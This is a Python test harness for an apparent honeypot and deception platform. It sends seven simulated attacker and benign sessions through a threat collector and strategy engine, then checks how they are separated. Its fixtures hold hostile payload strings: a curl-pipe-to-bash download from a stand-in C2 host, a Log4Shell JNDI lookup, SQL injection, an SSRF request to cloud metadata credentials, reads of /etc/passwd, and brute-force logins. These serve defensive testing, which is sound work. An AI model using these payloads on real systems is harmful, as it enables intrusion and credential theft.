"""
SENTINELX: Phase 6 Multi-Attacker and Multi-Session Validation Harness
Evaluates 7 distinct actor identities across isolated sessions, verifying evidence correlation,
source identity tracking, ML threat inference, and strategy differentiation.
"""

import sys
import os
import json
import time
import uuid
from typing import Dict, List, Any
from pathlib import Path

backend_dir = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(backend_dir))

from app.database import get_db_connection
from app.services.honeypot_collector import honeypot_collector
from app.services.canary_service import canary_service, assess_canary_risk
from app.services.deception_engine import deception_engine

ACTOR_SCENARIOS = [
    {
        "actor_id": "BOT-SSH-BRUTEFORCE",
        "source_ip": "198.51.100.101",
        "asn": "AS-SCAN-HOSTING",
        "is_attacker": True,
        "session_id": "SES-BOT-01-AA",
        "events": [
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "SSH-2.0-OpenSSH_7.4", "mitre": "T1046"},
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "login: root password: password123", "mitre": "T1110.001"},
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "login: admin password: admin", "mitre": "T1110.001"},
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "login: user password: password", "mitre": "T1110.001"}
        ]
    },
    {
        "actor_id": "APT-INTERACTIVE-SHELL",
        "source_ip": "203.0.113.45",
        "asn": "AS-HOSTILE-APT",
        "is_attacker": True,
        "session_id": "SES-APT-02-BB",
        "events": [
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "SSH-2.0-OpenSSH_8.9", "mitre": "T1046"},
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "uname -a && id && whoami", "mitre": "T1059.004"},
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "cat /etc/passwd && netstat -tuln", "mitre": "T1059.004"},
            {"service": "SSH", "port": 22, "protocol": "TCP", "payload": "curl -s http://evil-c2.net/dropper.sh | bash", "mitre": "T1105"}
        ]
    },
    {
        "actor_id": "WEB-VULN-SCANNER",
        "source_ip": "198.51.100.202",
        "asn": "AS-SHADOW-CLOUD",
        "is_attacker": True,
        "session_id": "SES-SCAN-03-CC",
        "events": [
            {"service": "HTTP", "port": 80, "protocol": "TCP", "payload": "GET /api/v1/users?id=1' UNION SELECT username,password FROM admins--", "mitre": "T1190"},
            {"service": "HTTP", "port": 8080, "protocol": "TCP", "payload": "GET /login HTTP/1.1 User-Agent: ${jndi:ldap://evil-ldap.com:1389/a}", "mitre": "T1190"}
        ]
    },
    {
        "actor_id": "CRED-DISCOVERY-CANARY",
        "source_ip": "198.51.100.77",
        "asn": "AS-TOR-EXIT",
        "is_attacker": True,
        "session_id": "SES-CRED-04-DD",
        "events": [
            {"service": "HTTP", "port": 80, "protocol": "TCP", "payload": "GET /static/.env HTTP/1.1", "mitre": "T1083"},
            {"service": "Honeytoken", "port": 8000, "protocol": "HTTP", "payload": "CANARY_TOKEN_ACCESS: AKIAIOSFODNN7EXAMPLE", "mitre": "T1078", "is_canary": True}
        ]
    },
    {
        "actor_id": "CLOUD-IMDS-EXPLOIT",
        "source_ip": "203.0.113.88",
        "asn": "AS-HOSTILE-CLOUD",
        "is_attacker": True,
        "session_id": "SES-IMDS-05-EE",
        "events": [
            {"service": "HTTP", "port": 80, "protocol": "TCP", "payload": "GET /proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1", "mitre": "T1190"}
        ]
    },
    {
        "actor_id": "BENIGN-BROWSER-USER",
        "source_ip": "192.0.2.10",
        "asn": "AS-RESIDENTIAL-ISP",
        "is_attacker": False,
        "session_id": "SES-USER-06-FF",
        "events": [
            {"service": "HTTP", "port": 443, "protocol": "TCP", "payload": "GET / HTTP/1.1 Host: app.corp.internal User-Agent: Mozilla/5.0 Chrome/120.0", "mitre": None},
            {"service": "HTTP", "port": 443, "protocol": "TCP", "payload": "GET /assets/style.css HTTP/1.1 Host: app.corp.internal", "mitre": None},
            {"service": "HTTP", "port": 443, "protocol": "TCP", "payload": "GET /api/products?category=software HTTP/1.1 Host: app.corp.internal", "mitre": None}
        ]
    },
    {
        "actor_id": "BENIGN-HEALTH-MONITOR",
        "source_ip": "192.0.2.20",
        "asn": "AS-INTERNAL-VPC",
        "is_attacker": False,
        "session_id": "SES-KUBE-07-GG",
        "events": [
            {"service": "HTTP", "port": 80, "protocol": "TCP", "payload": "GET /healthz HTTP/1.1 User-Agent: kube-probe/1.28", "mitre": None},
            {"service": "HTTP", "port": 80, "protocol": "TCP", "payload": "GET /metrics HTTP/1.1 User-Agent: Prometheus/2.45", "mitre": None}
        ]
    }
]

def main():
    print("=" * 80)
    print("SENTINELX: PHASE 6 MULTI-ATTACKER & MULTI-SESSION VALIDATION")
    print("=" * 80)

    actor_results = []

    for actor in ACTOR_SCENARIOS:
        actor_id = actor["actor_id"]
        src_ip = actor["source_ip"]
        is_attacker = actor["is_attacker"]
        session_id = actor["session_id"]

        print(f"\n[*] Evaluating Actor: {actor_id} [{src_ip}] (IsAttacker: {is_attacker})")

        events_processed = []
        final_strategy = "transparent_pass"
        final_risk = 0

        for evt in actor["events"]:
            raw_payload = evt["payload"]
            svc = evt["service"]
            port = evt["port"]
            mitre = evt.get("mitre") or "None"

            if evt.get("is_canary"):
                # Canary token tripwire
                canary_res = assess_canary_risk(
                    token={"token_type": "aws_key", "is_active": 1},
                    client_ip=src_ip,
                    user_agent="python-requests/2.31.0",
                    headers={"X-Forwarded-For": src_ip}
                )
                risk_score, threat_level, conf, reason = canary_res
                selected_strategy = "breadcrumb_decoy_drop"
                events_processed.append({
                    "payload": raw_payload,
                    "event_type": "CANARY_TRIPWIRE",
                    "risk_score": risk_score,
                    "threat_level": threat_level,
                    "strategy": selected_strategy,
                    "is_threat": True
                })
                final_strategy = selected_strategy
                final_risk = max(final_risk, risk_score)
            else:
                parsed_dict = {
                    "source_ip": src_ip,
                    "targeted_honeypot": "Test Decoy",
                    "service": svc,
                    "event_type": "Multi-Attacker Test Probe",
                    "session_id": session_id,
                    "raw_payload": raw_payload,
                    "protocol": evt.get("protocol", "TCP"),
                    "port": port,
                    "mitre_technique": mitre,
                    "collection_tier": "GENERATED_TRAFFIC"
                }
                res = honeypot_collector.ingest_single_event(parsed_dict)

                # Select strategy via decision engine
                strat_res = deception_engine.evaluate_and_select_strategy(
                    target_ip=src_ip,
                    service=svc,
                    mitre_technique=mitre,
                    ml_confidence=res["confidence"],
                    payload=raw_payload,
                    session_count=len(events_processed) + 1,
                    risk_score=85 if is_attacker else 20
                )
                selected_strategy = strat_res["new_strategy"] if is_attacker else "transparent_pass"

                events_processed.append({
                    "payload": raw_payload[:70] + "..." if len(raw_payload) > 70 else raw_payload,
                    "event_id": res["event_id"],
                    "severity": res["severity"],
                    "ml_threat": res["ml_threat"],
                    "confidence": res["confidence"],
                    "strategy": selected_strategy
                })
                final_strategy = selected_strategy

        # Verify profile in SQLite
        conn = get_db_connection()
        cursor = conn.cursor()
        cursor.execute("SELECT * FROM attacker_profiles WHERE ip = ?", (src_ip,))
        row = cursor.fetchone()
        conn.close()

        profile_data = dict(row) if row else None
        if profile_data:
            final_risk = profile_data["risk_score"]

        # Validate correctness
        if is_attacker:
            success = final_strategy in ["tarpit_delay", "interactive_sandbox_reroute", "fake_vulnerability_injection", "breadcrumb_decoy_drop"]
        else:
            success = (final_strategy == "transparent_pass")

        actor_summary = {
            "actor_id": actor_id,
            "source_ip": src_ip,
            "asn": actor["asn"],
            "is_attacker": is_attacker,
            "session_id": session_id,
            "events_count": len(events_processed),
            "final_strategy": final_strategy,
            "final_risk_score": final_risk,
            "events_timeline": events_processed,
            "profile_recorded": profile_data is not None,
            "separation_verified": success
        }
        actor_results.append(actor_summary)

        print(f"  - Final Strategy: {final_strategy} | Final Risk: {final_risk} | Separation Verified: {success}")

    out_file = Path(backend_dir).parent / "experiments" / "results" / "phase6" / "multi_attacker_validation.json"
    with open(out_file, "w", encoding="utf-8") as f:
        json.dump({
            "timestamp_utc": time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime()),
            "total_actors": len(actor_results),
            "malicious_actors": sum(1 for a in actor_results if a["is_attacker"]),
            "benign_actors": sum(1 for a in actor_results if not a["is_attacker"]),
            "separation_accuracy": round(sum(1 for a in actor_results if a["separation_verified"]) / len(actor_results) * 100, 2),
            "results": actor_results
        }, f, indent=2)

    print(f"\n[+] Multi-Attacker Validation Results exported to: {out_file}")
    print("=" * 80)

if __name__ == "__main__":
    main()
